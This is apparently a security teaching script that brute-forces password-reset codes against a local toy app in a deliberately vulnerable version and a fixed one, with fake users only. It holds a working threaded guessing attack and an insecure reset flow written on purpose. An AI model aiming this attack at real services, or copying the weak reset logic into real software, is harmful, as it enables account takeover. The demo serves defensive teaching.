"""Vibe Check #7: "I took over an account with the 'Forgot password' button."

A tiny app on localhost with a password-reset flow, in two versions:
  VULNERABLE  - 4-digit code, unlimited guesses, never expires
  FIXED       - 6-digit code from `secrets`, 5 guesses max, expires after 15 minutes

Fake users only, everything on 127.0.0.1, nothing is emailed.
Run:  python3 reset_code_bruteforce.py
"""
import json, random, secrets, threading, time, urllib.request
from concurrent.futures import ThreadPoolExecutor
from http.server import ThreadingHTTPServer, BaseHTTPRequestHandler


class App:
    def __init__(self, fixed):
        self.fixed, self.lock = fixed, threading.Lock()
        self.users = {f"user{i}@example.com": "old-password" for i in range(100)}
        self.codes = {}            # email -> [code, created, attempts]
        self.rng = random.Random()

    def forgot(self, email):
        if email not in self.users:
            return 200, {"msg": "if that email exists, we sent a code"}
        if self.fixed:
            code = f"{secrets.randbelow(10**6):06d}"          # 6 digits, cryptographically random
        else:
            code = f"{self.rng.randint(0, 9999):04d}"         # 4 digits
        with self.lock:
            self.codes[email] = [code, time.time(), 0]
        return 200, {"msg": "if that email exists, we sent a code"}   # (the code itself is 'emailed', never returned)

    def reset(self, email, code, new_pw):
        with self.lock:
            rec = self.codes.get(email)
            if not rec:
                return 400, {"error": "no reset requested"}
            if self.fixed:
                if time.time() - rec[1] > 15 * 60:
                    del self.codes[email]; return 400, {"error": "code expired"}
                if rec[2] >= 5:
                    return 429, {"error": "too many attempts, request a new code"}
            rec[2] += 1
            if secrets.compare_digest(code, rec[0]):
                self.users[email] = new_pw
                del self.codes[email]
                return 200, {"msg": "password changed"}
        return 400, {"error": "wrong code"}


def serve(app, port):
    class H(BaseHTTPRequestHandler):
        def do_POST(self):
            b = json.loads(self.rfile.read(int(self.headers.get("Content-Length", 0))) or b"{}")
            if self.path == "/forgot":
                code, out = app.forgot(b.get("email", ""))
            else:
                code, out = app.reset(b.get("email", ""), str(b.get("code", "")), b.get("new_password", ""))
            data = json.dumps(out).encode()
            self.send_response(code); self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(data))); self.end_headers(); self.wfile.write(data)

        def log_message(self, *a):
            pass
    ThreadingHTTPServer.request_queue_size = 128
    srv = ThreadingHTTPServer(("127.0.0.1", port), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def post(port, path, body):
    req = urllib.request.Request(f"http://127.0.0.1:{port}{path}", json.dumps(body).encode(), {"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, json.loads(r.read())
    except urllib.error.HTTPError as e:
        return e.code, json.loads(e.read())
    except OSError:
        return 0, {}


def attack(port, email, digits, workers=8):
    """ask for a reset code for the victim, then try every code"""
    post(port, "/forgot", {"email": email})
    found, tries, stop = [None], [0], threading.Event()
    lk = threading.Lock()

    def guess(n):
        if stop.is_set():
            return
        c = f"{n:0{digits}d}"
        code, out = post(port, "/reset", {"email": email, "code": c, "new_password": "attacker-owns-this"})
        with lk:
            tries[0] += 1
        if code == 200:
            found[0] = c; stop.set()
        elif code == 429:
            stop.set()
    t0 = time.perf_counter()
    with ThreadPoolExecutor(workers) as ex:
        list(ex.map(guess, range(10 ** digits) if digits == 4 else range(10 ** digits)))
    return found[0], tries[0], time.perf_counter() - t0


if __name__ == "__main__":
    vul, fix = App(False), App(True)
    s1, s2 = serve(vul, 8771), serve(fix, 8772)

    print("=== VULNERABLE: 4-digit code, unlimited guesses ===")
    times, guesses = [], []
    for i in range(5):
        email = f"user{i}@example.com"
        code, n, dt = attack(8771, email, 4)
        owned = vul.users[email] == "attacker-owns-this"
        times.append(dt); guesses.append(n)
        print(f"  victim {i + 1}: code {code} found after {n:,} guesses in {dt:.2f} s, account taken over: {owned}")
    print(f"  average: {sum(times) / len(times):.2f} s, {sum(guesses) / len(guesses):,.0f} guesses; worst case is 10,000 guesses")

    print("\n=== FIXED: 6-digit secrets code, 5 guesses, 15-minute expiry ===")
    email = "user50@example.com"
    post(8772, "/forgot", {"email": email})
    for n in range(7):
        code, out = post(8772, "/reset", {"email": email, "code": f"{n:06d}", "new_password": "x"})
        print(f"  guess {n + 1}: HTTP {code} {out}")
    # many full attacks: each one requests a fresh code and uses its 5 guesses
    wins, runs = 0, 1000
    random.seed(7)
    t0 = time.perf_counter()
    for r in range(runs):
        email = f"user{r % 100}@example.com"
        post(8772, "/forgot", {"email": email})
        for g in random.sample(range(10 ** 6), 5):
            code, _ = post(8772, "/reset", {"email": email, "code": f"{g:06d}", "new_password": "attacker-owns-this"})
            if code == 200:
                wins += 1; break
    dt = time.perf_counter() - t0
    print(f"\n  {runs:,} attacks x 5 guesses = {runs * 5:,} guesses: {wins} accounts taken over ({dt:.1f} s)")
    print(f"  chance per attack: 5 / 1,000,000 = {5 / 1e6:.4%}")
    print(f"  accounts owned: {sum(1 for v in fix.users.values() if v == 'attacker-owns-this')}")
    s1.shutdown(); s2.shutdown()
